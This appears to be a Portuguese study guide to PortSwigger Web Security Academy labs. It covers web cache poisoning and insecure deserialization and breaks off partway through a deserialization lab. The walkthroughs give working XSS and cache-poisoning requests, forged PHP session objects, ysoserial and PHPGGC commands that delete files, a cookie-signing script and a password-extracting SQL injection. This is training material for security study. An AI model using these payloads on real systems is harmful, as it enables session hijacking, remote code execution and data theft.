# Segurança Web Avançada — PortSwigger Web Security Academy
## Cobertura Completa: Web Cache Poisoning, Insecure Deserialization, Information Disclosure e HTTP Host Header Attacks

---

# PARTE 1 — WEB CACHE POISONING (13 Labs)

## Conceitos Fundamentais

**Web Cache Poisoning** é uma técnica avançada onde o atacante explora o comportamento do servidor web e do cache para que uma resposta HTTP maliciosa seja servida a outros usuários.

### Como os Caches Funcionam

Os caches ficam entre o servidor e os usuários, armazenando respostas para reduzir a carga no servidor. Quando uma requisição chega, o cache usa uma **cache key** (geralmente a linha de requisição + header `Host`) para determinar se existe uma resposta em cache. Componentes fora dessa chave são chamados de **unkeyed inputs** — ignorados pelo cache mas processados pelo servidor.

**Princípio-chave:** Se a cache key de uma nova requisição corresponde a uma requisição anterior, a mesma resposta em cache é servida independentemente de variações nos inputs não-keyed.

### Como Identificar Unkeyed Inputs

1. **Manualmente:** Adicionar headers/parâmetros aleatórios e observar mudanças na resposta
2. **Param Miner (extensão do Burp):** Automatiza a descoberta testando listas extensas de headers
   - Clique com botão direito na requisição > "Guess headers"
   - Resultados aparecem no painel Issues ou aba Output do Burp

### Headers de Cache Importantes

| Header | Função |
|--------|--------|
| `X-Forwarded-Host` | Substitui o Host original para geração de URLs absolutas |
| `X-Forwarded-Scheme` | Indica o protocolo original (HTTP/HTTPS) |
| `X-Forwarded-For` | IP do cliente original |
| `X-Original-URL` | URL original da requisição |
| `X-Host` | Alternativa ao X-Forwarded-Host em alguns stacks |
| `Forwarded` | Header padrão RFC 7239 |
| `X-Cache` | Indica `miss` (não em cache) ou `hit` (servido do cache) |
| `Cache-Control` | Controla comportamento de cacheamento |
| `Vary` | Define quais componentes da requisição afetam o cache |

### Metodologia de Ataque (3 etapas)

1. **Identificar unkeyed inputs** que o servidor processa mas o cache ignora
2. **Elicitar resposta prejudicial** — injetar payload que é refletido/executado
3. **Conseguir que seja cacheado** — remover cache-buster, reenviar até `X-Cache: hit`

### Categorias de Exploração

**Falhas de Design:**
- XSS via resposta cacheada
- Manipulação de importação de recursos
- Vulnerabilidades em cookies
- Exploração baseada em DOM
- Divulgação de informação via headers de cache

**Falhas de Implementação:**
- Porta não-keyed
- Query string não-keyed
- Parâmetros não-keyed
- Parameter cloaking
- Cache key injection
- Chaves normalizadas

---

## Labs de Web Cache Poisoning

---

### Lab 1 — Web Cache Poisoning with an Unkeyed Header
**Nível:** Apprentice  
**Objetivo:** Envenenar o cache com uma resposta que execute `alert(document.cookie)` no navegador do visitante.

**Contexto:** O servidor usa o header `X-Forwarded-Host` (não incluído na cache key) para gerar URLs absolutas em importações de JavaScript. Usuários visitam regularmente a página inicial.

**Passos:**

1. Abra o Burp Suite e navegue até a página inicial do lab capturando a requisição no Proxy
2. Envie a requisição `GET /` para o Repeater
3. Adicione um parâmetro cache-buster: `GET /?cb=1234`
4. Adicione o header `X-Forwarded-Host: example.com` e envie a requisição
5. Observe na resposta que o header é usado para gerar URL absoluta de `/resources/js/tracking.js`
6. No servidor de exploração, crie o arquivo `/resources/js/tracking.js` com o conteúdo:
   ```javascript
   alert(document.cookie)
   ```
7. Altere o header para: `X-Forwarded-Host: SEU-ID.exploit-server.net`
8. Reenvie a requisição várias vezes até observar:
   - A URL do exploit server refletida na resposta
   - `X-Cache: hit` no header de resposta
9. Remova o parâmetro `?cb=1234` da URL
10. Continue reenviando até envenenas o cache da rota `/`

**Payload:**
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net

```

**Conteúdo do arquivo no exploit server (`/resources/js/tracking.js`):**
```javascript
alert(document.cookie)
```

---

### Lab 2 — Web Cache Poisoning with an Unkeyed Cookie
**Nível:** Apprentice  
**Objetivo:** Executar `alert(1)` explorando um cookie não incluído na cache key.

**Contexto:** O valor de um cookie (`fehost`) é refletido diretamente na resposta sem sanitização adequada, mas não faz parte da cache key.

**Passos:**

1. Navegue até a página inicial com o Burp Proxy ativo
2. Envie a requisição `GET /` para o Repeater
3. Adicione cache-buster: `GET /?cb=1`
4. Observe o cookie `fehost` sendo enviado na requisição
5. Observe que o valor do cookie é refletido na resposta dentro de uma string JavaScript
6. Modifique o valor do cookie para quebrar a string e injetar XSS:
   ```
   Cookie: fehost="-alert(1)-"
   ```
7. Verifique que o payload é refletido na resposta
8. Remova o cache-buster e reenvie repetidamente até `X-Cache: hit`

**Payload:**
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: fehost="-alert(1)-"

```

**Resultado na resposta:**
```javascript
// Antes (original):
var host = 'prod-cache.example.com';
// Após envenenamento:
var host = '"-alert(1)-"';
```

---

### Lab 3 — Web Cache Poisoning with Multiple Headers
**Nível:** Practitioner  
**Objetivo:** Executar `alert(document.cookie)` combinando múltiplos headers não-keyed.

**Contexto:** Um único header não é suficiente — é necessário combinar `X-Forwarded-Scheme` e `X-Forwarded-Host` para redirecionar o carregamento de um script para o servidor do atacante.

**Passos:**

1. Localize a requisição para `/resources/js/tracking.js` no histórico do Proxy
2. Envie para o Repeater com cache-buster
3. Teste `X-Forwarded-Scheme: nothttps` isoladamente — observe que gera redirecionamento 302
4. Adicione também `X-Forwarded-Host: example.com` — observe que o redirecionamento aponta para o host especificado
5. No exploit server, crie `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. Configure os dois headers apontando para o exploit server:
   ```
   X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net
   X-Forwarded-Scheme: nothttps
   ```
7. Reenvie até `X-Cache: hit`
8. Remova cache-buster e continue reenviando para manter o envenenamento

**Payload (headers na requisição):**
```http
GET /resources/js/tracking.js HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net
X-Forwarded-Scheme: nothttps

```

---

### Lab 4 — Targeted Web Cache Poisoning Using an Unknown Header
**Nível:** Practitioner  
**Objetivo:** Envenenas o cache direcionado ao subconjunto específico de usuários que inclui a vítima alvo, executando `alert(document.cookie)`.

**Contexto:** Um header desconhecido (`X-Host`) é usado para gerar URLs. A vítima usa um User-Agent específico, e o cache varia por User-Agent, então o envenenamento deve ser feito com o User-Agent correto.

**Passos:**

1. Carregue a página inicial com Burp ativo
2. Use o Param Miner: clique direito na requisição GET > "Guess headers"
3. Aguarde o Param Miner identificar o header `X-Host`
4. No Repeater, adicione `X-Host: example.com` com cache-buster e confirme que a URL é usada em `/resources/js/tracking.js`
5. Configure exploit server com `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. **Identificar o User-Agent da vítima:** Poste um comentário no blog contendo:
   ```html
   <img src="https://SEU-EXPLOIT-SERVER.net/foo" />
   ```
7. Verifique o access log do exploit server para encontrar requisições de outros User-Agents
8. Copie o User-Agent da vítima
9. No Repeater, configure:
   ```
   X-Host: EXPLOIT-SERVER-ID.exploit-server.net
   User-Agent: [User-Agent da vítima copiado]
   ```
10. Remova o cache-buster e reenvie até o cache ser envenenado para esse User-Agent

**Payload:**
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Host: EXPLOIT-SERVER-ID.exploit-server.net
User-Agent: [User-Agent capturado da vítima]

```

---

### Lab 5 — Web Cache Poisoning via an Unkeyed Query String
**Nível:** Practitioner  
**Objetivo:** Executar `alert(1)` explorando uma query string não incluída na cache key.

**Contexto:** O cache exclui toda a query string da cache key. Parâmetros na query string são refletidos na resposta.

**Passos:**

1. Carregue a página inicial e envie para o Repeater
2. Adicione um parâmetro arbitrário: `GET /?arbitrary=test` — observe que recebe cache miss e o parâmetro é refletido
3. Adicione `Origin: https://example.com` como cache buster (não altera a cache key mas força cache miss)
4. Injete o payload XSS na query string:
   ```
   GET /?evil='/><script>alert(1)</script>
   ```
5. Confirme que o payload aparece refletido na resposta sem encoding
6. Remova o header `Origin` para remover o cache buster
7. Reenvie repetidamente até `X-Cache: hit`

**Payload:**
```http
GET /?evil='/><script>alert(1)</script> HTTP/1.1
Host: LAB-ID.web-security-academy.net

```

**Por que funciona:** O cache usa apenas o caminho base (`/`) como chave, ignorando a query string. O servidor reflete a query string sem sanitização.

---

### Lab 6 — Web Cache Poisoning via an Unkeyed Query Parameter
**Nível:** Practitioner  
**Objetivo:** Executar `alert(1)` explorando um parâmetro específico excluído da cache key.

**Contexto:** Diferente do lab anterior (onde toda a query string é excluída), aqui apenas parâmetros específicos de rastreamento (`utm_content`) são excluídos da cache key.

**Passos:**

1. Carregue a página inicial e analise a resposta
2. Use Param Miner para identificar parâmetros não-keyed: clique direito > "Guess parameters"
3. Identifique que `utm_content` não está incluído na cache key
4. Injete payload XSS via `utm_content`:
   ```
   GET /?utm_content='/><script>alert(1)</script>
   ```
5. Confirme reflexão sem encoding na resposta
6. Use `Origin` como cache buster inicialmente para confirmar; depois remova
7. Reenvie sem o cache buster até `X-Cache: hit`

**Payload:**
```http
GET /?utm_content='/><script>alert(1)</script> HTTP/1.1
Host: LAB-ID.web-security-academy.net

```

---

### Lab 7 — Parameter Cloaking
**Nível:** Practitioner  
**Objetivo:** Explorar inconsistência de parsing entre cache e backend Rails para executar código arbitrário via callback envenenado.

**Contexto:** O framework Ruby on Rails usa `;` para separar parâmetros (tratando `;utm_content=x;callback=alert(1)` como parâmetros separados). O cache não entende essa sintaxe e ignora apenas `utm_content`. O parâmetro `callback` define a função chamada no arquivo JavaScript `geolocate.js`.

**Passos:**

1. Envie requisição para `/js/geolocate.js?callback=setCountryCookie` no Repeater
2. Observe que a resposta chama a função especificada no parâmetro `callback`
3. Use Param Miner para identificar parâmetros não-keyed: descobre `utm_content`
4. Construa o payload de parameter cloaking — o Rails interpreta `;callback=alert(1)` dentro de `utm_content` como um parâmetro separado:
   ```
   GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=alert(1)
   ```
5. O cache ignora `utm_content` mas o Rails usa `callback=alert(1)` como valor final
6. Reenvie sem cache buster até `X-Cache: hit`

**Payload:**
```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=alert(1) HTTP/1.1
Host: LAB-ID.web-security-academy.net

```

**Mecanismo:** Cache key = `/js/geolocate.js?callback=setCountryCookie`. Backend Rails = processa `callback=alert(1)` (último parâmetro vence).

---

### Lab 8 — Web Cache Poisoning via a Fat GET Request
**Nível:** Practitioner  
**Objetivo:** Injetar payload no corpo de uma requisição GET para envenenar o cache com um callback malicioso.

**Contexto:** O servidor suporta "fat GET requests" — aceita um corpo em requisições GET. O parâmetro no corpo sobrescreve o da query string no backend, mas o cache usa apenas a query string como chave.

**Passos:**

1. Envie `GET /js/geolocate.js?callback=setCountryCookie` para o Repeater
2. Observe que `callback` define a função chamada na resposta
3. Adicione um corpo à requisição GET com o mesmo parâmetro mas valor malicioso:
   ```
   callback=alert(1)
   ```
4. Adicione o header `Content-Type: application/x-www-form-urlencoded`
5. A cache key usa `callback=setCountryCookie` (da query string)
6. O backend usa `callback=alert(1)` (do corpo — o último valor vence)
7. Reenvie até `X-Cache: hit`

**Payload:**
```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

callback=alert(1)
```

---

### Lab 9 — URL Normalization
**Nível:** Practitioner  
**Objetivo:** Explorar a normalização de URLs pelo cache para entregar XSS que o browser normalmente bloquearia.

**Contexto:** O browser URL-encoda caracteres especiais antes de enviar, mas o cache armazena a versão decodificada/normalizada. Isso permite injetar payloads que o browser codificaria mas que o cache entrega já decodificados.

**Passos:**

1. No Repeater (não no browser), injete XSS diretamente no path:
   ```
   GET /random</p><script>alert(1)</script><p>foo HTTP/1.1
   ```
2. O cache normaliza o path e armazena a resposta com o script
3. Quando a vítima acessa a URL (mesmo que o browser envie encoding), o cache retorna a versão armazenada com o script decodificado
4. Reenvie repetidamente a requisição pelo Repeater até `X-Cache: hit`
5. Gere a URL para enviar à vítima (o importante é o cache key, não o encoding)

**Payload (enviado pelo Burp Repeater, não pelo browser):**
```http
GET /random</p><script>alert(1)</script><p>foo HTTP/1.1
Host: LAB-ID.web-security-academy.net

```

**Por que o browser não é suficiente:** O browser codifica `<` como `%3C`, mas o Repeater envia raw. O cache armazena a versão normalizada e a serve para qualquer requisição com a mesma cache key.

---

### Lab 10 — Web Cache Poisoning to Exploit a DOM Vulnerability via a Cache with Strict Cacheability Criteria
**Nível:** Expert  
**Objetivo:** Envenenar o cache com JSON malicioso para explorar um DOM XSS via `initTranslations()`, contornando critérios estritos de cacheabilidade.

**Contexto:** A função `initTranslations()` carrega um JSON de traduções e o processa de forma insegura no DOM. O cache tem critérios estritos mas pode ser envenenado via `X-Forwarded-Host` apontando para um servidor com JSON malicioso.

**Passos:**

1. Analise a página inicial — identifique a função `initTranslations()` no JavaScript
2. Descubra que ela faz requisição para `/resources/json/translations.json`
3. Use Param Miner para identificar `X-Forwarded-Host` como unkeyed
4. No exploit server, crie `/resources/json/translations.json` com CORS headers e payload:
   ```json
   {
     "en": {"name": "English"},
     "es": {
       "name": "español",
       "translations": {
         "Return to list": "Volver a la lista",
         "View details": "</a><img src=1 onerror='alert(document.cookie)' />",
         "Description:": "Descripción"
       }
     }
   }
   ```
   Com headers no exploit server:
   ```
   Access-Control-Allow-Origin: *
   Content-Type: application/json
   ```
5. Adicione na requisição: `X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net`
6. Reenvie até `X-Cache: hit`

**Payload do JSON malicioso:**
```json
{"en":{"name":"English"},"es":{"name":"español","translations":{"Return to list":"Volver","View details":"</a><img src=1 onerror='alert(document.cookie)'>","Description:":"Descripción"}}}
```

---

### Lab 11 — Combining Web Cache Poisoning Vulnerabilities
**Nível:** Expert  
**Objetivo:** Encadear múltiplas vulnerabilidades de cache poisoning para envenenar o cache de um endpoint e redirecionar usuários para uma página com XSS via traduções corrompidas.

**Contexto:** Combina `X-Forwarded-Host` (para envenenas o JSON de traduções) com `X-Original-URL` (para forçar o redirecionamento de idioma), encadeando dois ataques distintos de cache poisoning.

**Passos:**

1. Use Param Miner para descobrir `X-Forwarded-Host` e `X-Original-URL` como unkeyed
2. Identifique DOM-XSS na função `initTranslations()` — afeta usuários não-ingleses
3. Configure JSON malicioso no exploit server com payload XSS nas traduções espanholas
4. **Ataque 1:** Envenenas `/?localized=1` com JSON malicioso via `X-Forwarded-Host`
5. **Ataque 2:** Envenenas a home page para redirecionar usuários ingleses para `/?localized=1` usando `X-Original-URL: /setlang\es` (a barra invertida é normalizada para `/setlang/es`)
6. Execute ambos os ataques em sequência e mantenha o cache envenenado
7. Quando a vítima visita a home page, é redirecionada para a página com o JSON malicioso que dispara o XSS

**Payloads:**
```http
# Ataque 1 - Envenenar o JSON de traduções
GET /?localized=1 HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net

# Ataque 2 - Redirecionar usuários para página envenenada
GET / HTTP/1.1
X-Original-URL: /setlang\es

```

**JSON malicioso no exploit server:**
```json
{"en":{"name":"English"},"es":{"name":"español","translations":{"Return to list":"Volver a la lista","View details":"</a><img src=1 onerror='alert(document.cookie)' />","Description:":"Descripción"}}}
```

---

### Lab 12 — Cache Key Injection
**Nível:** Expert  
**Objetivo:** Explorar falta de sanitização de entradas na construção da cache key para injetar separadores e criar entradas de cache maliciosas.

**Contexto:** Quando componentes da cache key não são devidamente sanitizados, um atacante pode injetar separadores para manipular como a cache key é construída e armazenada.

**Passos:**

1. Analise como a aplicação constrói cache keys (observe headers `Vary`)
2. Identifique que o valor do parâmetro `lang` é incluído na cache key sem sanitização
3. Injete um separador (`\r\n`) no parâmetro para quebrar a cache key:
   ```
   GET /js/localize.js?lang=en%0d%0aX-Cache-Key:%20poisoned
   ```
4. Isso cria uma entrada de cache com uma chave malformada que pode ser explorada
5. Encadeie com injeção de headers para envenenamento completo

**Payload:**
```http
GET /js/localize.js?lang=en%0d%0aX-Cache-Key:%20poisoned HTTP/1.1
Host: LAB-ID.web-security-academy.net

```

---

### Lab 13 — Internal Cache Poisoning
**Nível:** Expert  
**Objetivo:** Envenenas um cache interno (integrado à aplicação) que opera independentemente do cache CDN externo.

**Contexto:** Algumas aplicações possuem caches internos que podem ser envenenados separadamente do cache externo, permitindo ataques direcionados a usuários específicos.

**Passos:**

1. Identifique a presença de um cache interno analisando headers de resposta incomuns
2. Descubra que o cache interno usa uma lógica diferente do cache externo
3. Injete payload via header unkeyed que afeta o cache interno
4. O envenenamento persiste no cache interno independentemente do cache CDN
5. Usuários autenticados que acessam o recurso recebem a resposta envenenada do cache interno

**Técnica geral:**
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net

```

---

# PARTE 2 — INSECURE DESERIALIZATION (10 Labs)

## Conceitos Fundamentais

**Serialização** converte estruturas de dados complexas em formato adequado para transmissão ou armazenamento (bytestream). **Desserialização** reverte esse processo, reconstruindo o objeto original.

**Insecure Deserialization** ocorre quando dados controláveis pelo usuário são desserializados pela aplicação, permitindo manipular objetos e injetar dados maliciosos.

### Por que é Perigosa

- "Objetos de qualquer classe disponível ao site serão desserializados e instanciados, independentemente de qual classe era esperada"
- Isso permite injeção de objetos onde instanciação de classe inesperada dispara código malicioso **antes** da desserialização completar
- Magic methods executam automaticamente durante desserialização

### Formato de Serialização PHP

```
O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:1;}
```

**Tipos:**
- `s:N:"string"` — string de N caracteres
- `i:N` — inteiro N
- `b:1` / `b:0` — booleano true/false
- `O:N:"ClassName":P:{...}` — objeto da classe com P propriedades
- `a:N:{...}` — array com N elementos

### Formato de Serialização Java

- Objeto Java serializado começa com bytes `ac ed` (hex) ou `rO0` (Base64)
- O método `readObject()` é invocado automaticamente durante desserialização
- Identifique cookies/tokens com prefixo `rO0AB` — são objetos Java serializados em Base64

### Magic Methods PHP

| Método | Quando executa |
|--------|---------------|
| `__wakeup()` | Após `unserialize()` |
| `__destruct()` | Quando objeto é destruído |
| `__get()` | Ao acessar propriedade inacessível |
| `__toString()` | Ao converter objeto para string |
| `__sleep()` | Antes de `serialize()` |

### Gadget Chains

Sequências de métodos encadeados que passam dados do atacante através de código da aplicação até atingir um "sink" perigoso (como `exec()`, `unlink()`, `eval()`).

### Ferramentas

- **ysoserial** — Gera payloads Java serializados usando gadget chains conhecidas
- **PHPGGC** — Gera gadget chains PHP para frameworks populares (Symfony, Laravel, Guzzle, etc.)

---

## Labs de Insecure Deserialization

---

### Lab 1 — Modifying Serialized Objects
**Nível:** Apprentice  
**Objetivo:** Modificar o cookie de sessão serializado para obter privilégios administrativos e deletar o usuário carlos.

**Passos:**

1. Faça login com `wiener:peter`
2. Capture a requisição `GET /my-account` no Burp Proxy
3. Localize o cookie de sessão — é URL-encoded + Base64
4. No Repeater, use o painel Inspector do Burp para decodificar o cookie
5. Observe o objeto PHP serializado:
   ```
   O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
   ```
6. Altere `b:0` para `b:1` no atributo `admin`
7. Re-encode e substitua o cookie
8. Reenvie a requisição — a resposta deve conter link para `/admin`
9. Acesse `/admin/delete?username=carlos`

**Payload PHP serializado:**
```
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
```

**Codificação:**
```bash
echo -n 'O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}' | base64
```

---

### Lab 2 — Modifying Serialized Data Types
**Nível:** Practitioner  
**Objetivo:** Explorar comparação fraca (loose comparison `==`) do PHP para bypass de autenticação e deletar carlos.

**Contexto:** O PHP usa `==` para comparar o `access_token` do objeto com o valor no banco de dados. Em PHP, `0 == "qualquerstring"` resulta em `true` — um inteiro 0 é igual a qualquer string quando comparados com `==`.

**Passos:**

1. Faça login com `wiener:peter` e capture o cookie
2. Decodifique o cookie — objeto PHP com `access_token` como string
3. Modifique o objeto:
   - Mude `username` de `wiener` para `administrator` (ajuste o comprimento: 13 chars)
   - Mude `access_token` de tipo string (`s`) para inteiro (`i`) com valor `0`
4. O PHP comparará `i:0 == "real_access_token"` → `true`
5. Encode e substitua o cookie
6. Acesse `/admin/delete?username=carlos`

**Payload PHP serializado:**
```
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}
```

**Nota crítica:** Remova as aspas ao redor do valor inteiro — `i:0` não `i:"0"`.

---

### Lab 3 — Using Application Functionality to Exploit Insecure Deserialization
**Nível:** Practitioner  
**Objetivo:** Modificar o `avatar_link` no objeto serializado para deletar `/home/carlos/morale.txt` ao usar a funcionalidade de deleção de conta.

**Contexto:** Ao deletar a conta, o servidor desserializa o objeto de sessão e usa o `avatar_link` para deletar o avatar do usuário. Modificando esse link para apontar para um arquivo alvo, o servidor deleta esse arquivo.

**Passos:**

1. Faça login com `wiener:peter` e crie uma segunda conta de backup
2. Acesse "My account" e localize a opção de upload de avatar e deleção de conta
3. Capture a requisição de deleção de conta no Repeater
4. Decodifique o cookie de sessão e identifique `avatar_link`
5. Modifique `avatar_link` para apontar para o arquivo alvo:
   ```
   s:11:"avatar_link";s:23:"/home/carlos/morale.txt"
   ```
6. Encode o payload e substitua o cookie
7. Altere a requisição para `POST /my-account/delete`
8. Envie — o servidor deleta a conta E o arquivo especificado no `avatar_link`

**Payload PHP serializado (parcial):**
```
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"ACCESS_TOKEN_AQUI";s:11:"avatar_link";s:23:"/home/carlos/morale.txt";}
```

---

### Lab 4 — Arbitrary Object Injection in PHP
**Nível:** Practitioner  
**Objetivo:** Injetar um objeto da classe `CustomTemplate` que possui `__destruct()` chamando `unlink()` para deletar `/home/carlos/morale.txt`.

**Contexto:** O site desserializa cookies de sessão sem restrição de classe. A classe `CustomTemplate` tem um método `__destruct()` que deleta o arquivo especificado em `lock_file_path`.

**Passos:**

1. Faça login com `wiener:peter`
2. Explore o mapa do site no Burp — encontre referência a `/libs/CustomTemplate.php`
3. Acesse `/libs/CustomTemplate.php~` (arquivo de backup do editor de texto)
4. Analise o código-fonte — identifique o método mágico `__destruct()`:
   ```php
   function __destruct() {
       if (file_exists($this->lock_file_path)) {
           unlink($this->lock_file_path);
       }
   }
   ```
5. Construa o payload injetando um objeto `CustomTemplate`:
6. Encode em Base64 e substitua o cookie de sessão
7. Envie a requisição — durante a desserialização, `__destruct()` é chamado automaticamente

**Payload PHP serializado:**
```
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

**Componentes do payload:**
- `O:14:"CustomTemplate"` — Objeto da classe CustomTemplate (14 chars no nome)
- `:1:{...}` — 1 propriedade
- `s:14:"lock_file_path"` — Chave string (14 chars)
- `s:23:"/home/carlos/morale.txt"` — Valor string (23 chars)

---

### Lab 5 — Exploiting Java Deserialization with Apache Commons
**Nível:** Expert  
**Objetivo:** Usar ysoserial com a gadget chain `CommonsCollections4` para executar código remoto e deletar `/home/carlos/morale.txt`.

**Contexto:** O cookie de sessão contém um objeto Java serializado. O classpath da aplicação inclui Apache Commons Collections, possibilitando uso de gadget chains conhecidas.

**Passos:**

1. Faça login com `wiener:peter`
2. Capture a requisição `GET /my-account` e envie para o Repeater
3. Observe o cookie de sessão começando com `rO0AB` (objeto Java em Base64)
4. Baixe o ysoserial: https://github.com/frohoff/ysoserial
5. Gere o payload:

**Para Java 15 ou inferior:**
```bash
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

**Para Java 16 ou superior:**
```bash
java \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
  --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
  --add-opens=java.base/java.net=ALL-UNNAMED \
  --add-opens=java.base/java.util=ALL-UNNAMED \
  -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

6. Copie a saída Base64
7. No Repeater, substitua o valor do cookie pelo payload gerado
8. URL-encode o payload (Ctrl+U no Burp)
9. Envie a requisição

**Outros gadget chains ysoserial para testar:**
```bash
# Para descoberta (URLDNS — funciona em qualquer versão Java)
java -jar ysoserial-all.jar URLDNS 'http://SEU-COLLABORATOR.burpcollaborator.net' | base64

# Alternativas se CommonsCollections4 não funcionar
java -jar ysoserial-all.jar CommonsCollections1 'rm /home/carlos/morale.txt' | base64
java -jar ysoserial-all.jar CommonsCollections6 'rm /home/carlos/morale.txt' | base64
```

---

### Lab 6 — Exploiting PHP Deserialization with a Pre-built Gadget Chain
**Nível:** Expert  
**Objetivo:** Usar PHPGGC com a gadget chain do Symfony para executar RCE assinando o payload com a chave secreta extraída do phpinfo.

**Contexto:** O cookie é assinado com HMAC-SHA1 para evitar adulteração. No entanto, o phpinfo expõe a `SECRET_KEY`, permitindo gerar um cookie malicioso com assinatura válida.

**Passos:**

1. Faça login com `wiener:peter` e examine o cookie no Inspector do Burp
2. O cookie é Base64 com um payload serializado + assinatura HMAC-SHA1
3. Tente modificar o cookie — a mensagem de erro revela: **Symfony 4.3.6**
4. Acesse `/cgi-bin/phpinfo.php` e localize a variável `SECRET_KEY`
5. Gere o payload malicioso com PHPGGC:
   ```bash
   ./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
   ```
6. Use o script PHP abaixo para assinar o payload com a chave secreta:
   ```php
   <?php
   $payload = base64_decode('PAYLOAD_BASE64_AQUI');
   $secretKey = 'SECRET_KEY_AQUI';
   $cookie = base64_encode($payload);
   $hmac = hash_hmac('sha1', $cookie, $secretKey);
   echo urlencode($cookie . ':' . $hmac);
   ?>
   ```
7. Execute: `php assinar.php`
8. Substitua o cookie de sessão pelo valor gerado e envie

**Outros gadget chains PHPGGC para Symfony:**
```bash
./phpggc Symfony/RCE1 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE2 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE3 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64
```

---

### Lab 7 — Exploiting Ruby Deserialization Using a Documented Gadget Chain
**Nível:** Expert  
**Objetivo:** Usar um gadget chain documentado para Ruby 2.x-3.x para executar RCE via Marshal deserialization.

**Contexto:** O cookie de sessão contém um objeto Ruby serializado (Marshal). Existe um gadget chain universal documentado publicamente para Ruby 2.x-3.x.

**Passos:**

1. Faça login com `wiener:peter` e observe o cookie de sessão (objeto Marshal serializado)
2. Pesquise por "Universal Deserialisation Gadget for Ruby 2.x-3.x" por `vakzz` em `devcraft.io`
3. Copie o script Ruby do gadget chain
4. Modifique o script:
   - Altere o comando de `id` para `rm /home/carlos/morale.txt`
   - Substitua as duas últimas linhas por:
     ```ruby
     puts Base64.encode64(payload)
     ```
5. Execute o script Ruby modificado:
   ```bash
   ruby exploit.rb
   ```
6. Copie o Base64 gerado
7. No Repeater, substitua o cookie de sessão pelo payload
8. URL-encode e envie

**Script Ruby (template do gadget chain documentado):**
```ruby
require 'base64'

# Gadget chain baseado em: Gem::SpecFetcher e Gem::Installer
# via Net::WriteAdapter -> execução de comandos

class Exploit
  def initialize(cmd)
    @cmd = cmd
  end
end

# [Adaptar o script completo de devcraft.io conforme documentação]
# Substituir comando "id" por "rm /home/carlos/morale.txt"
# Adicionar ao final:
# puts Base64.encode64(Marshal.dump(payload))
```

---

### Lab 8 — Developing a Custom Gadget Chain for Java Deserialization
**Nível:** Expert  
**Objetivo:** Analisar o código-fonte Java disponível para construir uma gadget chain customizada que explora SQL injection via `readObject()` para extrair a senha do administrador.

**Passos:**

1. Faça login com `wiener:peter` — o cookie contém objeto Java serializado
2. Localize arquivos de backup no mapa do site:
   - `/backup/AccessTokenUser.java`
   - `/backup/ProductTemplate.java`
3. Analise `ProductTemplate.java` — o método `readObject()` injeta o atributo `id` numa query SQL sem sanitização:
   ```java
   // ProductTemplate.readObject() injeta this.id diretamente na query
   ```
4. Crie um programa Java para serializar um `ProductTemplate` com `id` malicioso:
   ```java
   ProductTemplate pt = new ProductTemplate("PAYLOAD_SQL_AQUI");
   // Serialize e encode em Base64
   ```
5. **Fase 1 — Confirmar SQL injection:** Use `id = '` (apóstrofo simples) → erro revela estrutura
6. **Fase 2 — Enumerar colunas:** Teste com `UNION SELECT NULL` até encontrar 8 colunas
7. **Fase 3 — Extrair senha:**
   ```sql
   ' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--
   ```
   O erro de tipo revela a senha na mensagem de erro
8. Faça login como `administrator` com a senha extraída
9. Acesse `/admin` e delete o usuário carlos

**Payload SQL (injetado via id do ProductTemplate serializado):**
```sql
' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--
```

---

### Lab 9 — Developing a Custom PHP Gadget Chain
**Nível:** Expert  
**Objetivo:** Analisar o código-fonte PHP para construir uma gadget chain customizada encadeando `CustomTemplate.__wakeup()` → `DefaultMap.__get()` → `call_user_func()` → `exec()`.

**Passos:**

1. Faça login com `wiener:peter`
2. Identifique referência a `/cgi-bin/libs/CustomTemplate.php` no mapa do site
3. Acesse `/cgi-bin/libs/CustomTemplate.php~` para obter o código-fonte
4. Analise a cadeia de gadgets:
   ```
   CustomTemplate.__wakeup() 
     → acessa $this->desc 
       → DefaultMap.__get() (quando desc não existe como propriedade)
         → call_user_func($this->callback, $arg)
           → exec("rm /home/carlos/morale.txt")
   ```
5. Construa o payload PHP serializado encadeando as classes:
6. Encode em Base64, URL-encode e substitua o cookie de sessão

**Payload PHP serializado:**
```
